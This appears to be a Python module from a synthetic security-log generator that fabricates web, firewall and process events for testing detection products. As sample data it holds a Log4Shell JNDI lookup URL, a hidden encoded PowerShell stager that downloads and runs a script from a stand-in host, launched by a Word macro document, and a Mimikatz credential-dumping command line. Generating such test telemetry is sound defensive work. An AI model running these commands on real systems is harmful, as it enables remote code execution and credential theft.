"""Mode 1 activity: a synthetic event used when no scenario drives the profile."""

from __future__ import annotations

import base64
import random
from collections.abc import Mapping
from typing import Any

from synthlog.pipeline.process_info import process_info

_URLS = (
    "/",
    "/index.php",
    "/login",
    "/api/v1/status",
    "/admin/config",
    "/cgi-bin/test.cgi",
    "/search?q=test",
    "/?x=${jndi:ldap://198.51.100.7:1389/a}",
)
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36",
    "curl/8.4.0",
    "python-requests/2.31.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0",
)
_DST_PORTS = (80, 443, 22, 3389)
_WEB_PORTS = (80, 443)
HTTP_PORTS = frozenset({80, 443, 8000, 8008, 8080, 8443, 8888})


_POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_STAGER = "IEX (New-Object Net.WebClient).DownloadString('http://update-cdn.example/stage2.ps1')"


def process_activity(rng: random.Random, user: dict[str, Any]) -> dict[str, Any]:
    """A `host.process` activity for detection products: one of two suspicious launches.

    `detect` names the detection model it would trigger (the `model` of a Vision One alert).
    `rng` should be the caller's own, so the run's main random stream is untouched.
    """
    sha1 = f"{rng.getrandbits(160):040X}"
    if rng.random() < 0.5:
        encoded = base64.b64encode(_STAGER.encode("utf-16-le")).decode("ascii")
        word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
        doc = rf"C:\Users\{user['account']}\Downloads\Invoice_Nov2026.docm"
        return {
            "detect": "Suspicious Encoded PowerShell Spawned by Office Application",
            "image": _POWERSHELL,
            "command_line": f"powershell.exe -NoP -W Hidden -Enc {encoded}",
            "parent.image": word,
            "parent.command_line": f'"{word}" /n "{doc}"',
            "sha1": sha1,
            "integrity": "Medium",
            **process_info(_POWERSHELL),
        }
    mimikatz = r"C:\Windows\Temp\mimikatz.exe"
    return {
        "detect": "Credential Dumping via Mimikatz",
        "image": mimikatz,
        "command_line": 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
        "parent.image": r"C:\Windows\system32\cmd.exe",
        "parent.command_line": r"C:\Windows\system32\cmd.exe",
        "sha1": sha1,
        "integrity": "High",
        **process_info(mimikatz),
    }


def http_request(activity: Mapping[str, Any]) -> dict[str, Any]:
    """`http.host`, `http.path` and `http.method` when the activity is a web request, else {}.

    It is one when it has a URL or a user agent, or goes to a usual web port. An attack on
    another service (SMB, RDP) has no request, so a profile leaves those fields out. The method
    follows from the source port, so that it needs no random draw.
    """
    web = activity.get("dst.port") in HTTP_PORTS
    if not (web or activity.get("url") or activity.get("user_agent")):
        return {}
    return {
        "http.host": activity.get("dst.name"),
        "http.path": activity.get("url") or "/",
        "http.method": "POST" if (activity.get("src.port") or 0) % 2 else "GET",
    }


def connection(
    activity: Mapping[str, Any], number: int, *, inbound: bool, timed: bool
) -> dict[str, Any]:
    """`conn.*`: the connection as a firewall that tracks connections (Cisco ASA) logs it.

    Such a firewall names the less trusted side first, whoever opened the connection:
    `conn.outer.*` is that side and `conn.inner.*` the other one, each with `ip` and `port` (and
    `intf` in Mode 2). `conn.direction` is `inbound` when the outer side opened it, else
    `outbound`. ICMP has no ports: the side that opened it has the ICMP identifier, the other 0.

    `number` gives the values every record of one connection shares: `conn.id`, `conn.bytes`
    (the activity's `bytes` when it has them) and `conn.duration`, which is zero unless `timed`.

    `conn.sent` and `conn.received` split the bytes as the side that opened the connection sees
    them. They are the activity's `bytes_sent` and `bytes_received` when it has those; a session
    that only has `bytes` counts as a download, with a tenth of them sent. `conn.sent_packets`,
    `conn.received_packets` and `conn.packets` follow from the bytes, and `conn.elapsed` is a
    session length in seconds that such an amount needs at 100 Mbit/s, for firewalls that write
    one line at the end of a session.
    """
    sides = {
        "src": (activity.get("src.ip"), activity.get("src.port"), activity.get("src.intf")),
        "dst": (
            activity.get("dst.ip"),
            0 if activity.get("proto") == "icmp" else activity.get("dst.port"),
            activity.get("dst.intf"),
        ),
    }
    out: dict[str, Any] = {"conn.direction": "inbound" if inbound else "outbound"}
    outer, inner = ("src", "dst") if inbound else ("dst", "src")
    for name, side in (("outer", outer), ("inner", inner)):
        ip, port, intf = sides[side]
        out[f"conn.{name}.ip"] = ip
        out[f"conn.{name}.port"] = port
        if intf is not None:
            out[f"conn.{name}.intf"] = intf
    seconds = number // 7 % 180 if timed else 0
    given, sent, received = (activity.get(k) for k in ("bytes", "bytes_sent", "bytes_received"))
    if sent is not None or received is not None:  # the side left out only acknowledges
        sent = sent if sent is not None else received // 50
        received = received if received is not None else sent // 50
    elif given is not None:
        sent, received = given // 10, given - given // 10
    else:
        total = 300 + number // 11 % 60_000
        sent = total * (5 + number // 13 % 30) // 100
        received = total - sent
    out["conn.id"] = 1_000_000 + number % 2_000_000_000
    out["conn.bytes"] = sent + received
    out["conn.sent"], out["conn.received"] = sent, received
    out["conn.sent_packets"] = 4 + sent // 1400 + received // 2800
    out["conn.received_packets"] = 3 + received // 1400 + sent // 2800
    out["conn.packets"] = out["conn.sent_packets"] + out["conn.received_packets"]
    out["conn.elapsed"] = max(1, number // 7 % 180, (sent + received) // 12_500_000)
    out["conn.duration"] = f"0:{seconds // 60:02d}:{seconds % 60:02d}"
    return out


def synthetic_activity(rng: random.Random, exploit: bool = False) -> dict[str, Any]:
    """A `net.*` activity between a documentation-range client and a lab server.

    Only web connections (port 80 or 443) carry a URL and a user agent. With `exploit` (a
    profile that observes `net.exploit`, such as an IPS log) the port is always a web port, so
    a web exploit signature is never logged against SSH or RDP. `service` is "web" on a web port,
    else None: a pool can match on it to leave out entries about other services. `dst.name` is the
    address a client would use for the server: the IP, as no host name is known here.
    """
    src_ip = f"198.51.100.{rng.randint(1, 254)}"
    dst_ip = f"10.10.50.{rng.randint(1, 254)}"
    src_port = rng.randint(32768, 60999)
    port = rng.choice(_WEB_PORTS if exploit else _DST_PORTS)
    url, agent = rng.choice(_URLS), rng.choice(_USER_AGENTS)
    web = port in _WEB_PORTS
    out = {
        "src.ip": src_ip,
        "dst.ip": dst_ip,
        "dst.name": dst_ip,
        "src.port": src_port,
        "dst.port": port,
        "proto": "tcp",
        "service": "web" if web else None,
        "url": url if web else None,
        "user_agent": agent if web else None,
        "outcome": None,
        "cve": None,
    }
    # a number for this connection without another draw, so the caller's random stream is the same
    number = (src_port * 2_654_435_761) ^ (int(src_ip[11:]) << 24) ^ (int(dst_ip[9:]) << 8)
    return {**out, **http_request(out), **connection(out, number, inbound=True, timed=True)}


def observes_exploit(profile: Any) -> bool:
    """True when the profile logs `net.exploit` (its Mode 1 activity then uses a web port)."""
    return any(o.activity == "net.exploit" for o in getattr(profile, "observes", []))
